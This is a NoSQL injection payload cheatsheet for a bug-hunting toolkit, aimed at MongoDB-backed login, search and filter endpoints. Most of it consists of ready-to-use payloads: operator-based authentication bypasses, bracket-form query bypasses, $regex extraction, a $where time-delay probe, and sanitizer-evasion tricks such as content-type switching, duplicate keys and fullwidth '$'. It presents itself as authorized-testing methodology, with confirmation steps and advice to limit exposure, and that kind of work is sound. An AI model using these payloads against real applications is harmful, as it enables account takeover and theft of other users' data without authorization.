<!-- Original hiroX cheatsheet. Sources: PayloadsAllTheThings (MIT), Claude-BugHunter (CC BY 4.0). Payload strings preserved; prose original. -->
# NoSQL injection payload cheatsheet

## When to use
Reach for this when a JSON API, login, search, or filter endpoint may pass user input into MongoDB or another document store. The strongest signals are an Express or Node stack, JSON bodies where a string is expected, `$`-prefixed keys echoed in errors, or a query parameter accepted in both scalar and bracket-array form. Test auth bypass first: it is the shortest path to impact.

## Contexts and signals
| Context | What to try | What proves it |
|---|---|---|
| JSON login body | `{"username":{"$ne":null},"password":{"$ne":null}}` | Wrong credentials still yield a session |
| Form or query login | `username[$ne]=x&password[$ne]=x` | Body parser expands brackets into operators |
| Search or filter JSON | `{"q":{"$regex":"^hxc7391"}}` | Result set changes with a guessed prefix |
| String-concatenated filter | `' \|\| '1'=='1` and `' && this.p.match(/^a/) \|\| 'x'=='y` | Boolean oracle without operator support |
| `$where` enabled | `function(){var d=new Date();while(new Date()-d<5000){};return true;}` | Repeatable 5 second delay |
| Aggregation pipeline | `$function` or `$accumulator` payload | Server-side JS executes on Mongo 4.4+ |

## Canary
Use a random 4+ digit number, for example `hxc7391`, inside every regex or equality guess. A time probe should sleep 5 seconds and be compared against the same payload with a known-false predicate. Never trust a single request: measure baseline latency first, then repeat the true and false probes three times each.

## Minimal payloads
```
{"username": {"$ne": null}, "password": {"$ne": null}}
{"username": {"$gt": ""}, "password": {"$gt": ""}}
{"username": "admin", "password": {"$regex": "^hxc7391"}}
{"username": {"$in": ["admin", "root", "administrator"]}, "password": {"$gt": ""}}
username[$ne]=toto&password[$ne]=toto
username[$ne]=toto&password[$regex]=^bfc
{"q": {"$where": "function(){var d=new Date();while(new Date()-d<5000){};return true;}"}}
```

## Encoding and bypasses
- Switch `Content-Type` between `application/json` and `application/x-www-form-urlencoded`; the parser changes which operators are reachable.
- Duplicate JSON keys: `{"id":"10","id":"100"}` keeps the last value in common parsers and can drop a restrictive pre-condition.
- Wrap operators one level deeper when a sanitizer only inspects top-level keys.
- Try `$regex` with `^` for character-by-character extraction, and `$options: "i"` for case-insensitive matching.
- If `$` is filtered, try the fullwidth form `＄` and verify the backend actually normalizes it; do not assume.
- Where `$where` is disabled, look for `mapReduce`, `$expr`, or aggregation stage injection instead.

## Confirmation
Auth bypass is proven only by a valid authenticated session: a session cookie or token plus access to a post-login resource as the bypassed user. The control is the same request with the wrong password submitted as a plain string, which must fail. For a data leak, show a document tied to another identity that your account cannot normally read. For blind injection, show the true predicate delays 5 seconds three times while the false predicate (`$regex: "^zzqx7391"`) returns immediately each time.

## False positives and traps
- A 500 or a JSON parse error is not injection; it only proves malformed input.
- A success page that does not establish a session is not auth bypass.
- Operator keys reflected in an error message are not execution.
- Network jitter or a cold backend can mimic a time delay; use a paired false predicate.
- A sanitizer that strips `$` may leave `$where` reachable through a different content type.
- Do not dump a whole collection to prove impact; one cross-identity record is enough and limits exposure.

## Write-back
```
hx coverage set --class nosqli --shape 'json-auth-operator' --identity <identity> \
  --verdict tested|blocked|not_applicable|partial --evidence '<path>' --note '<what died>'
```
New endpoint: `hx op add --method POST --url '<url>' --auth <identity>`. Confirmed Medium or above: `hx finding add --title '<title>' --severity <sev> --class nosqli --asset <asset>` then `hx report new --finding <F-ID>`.
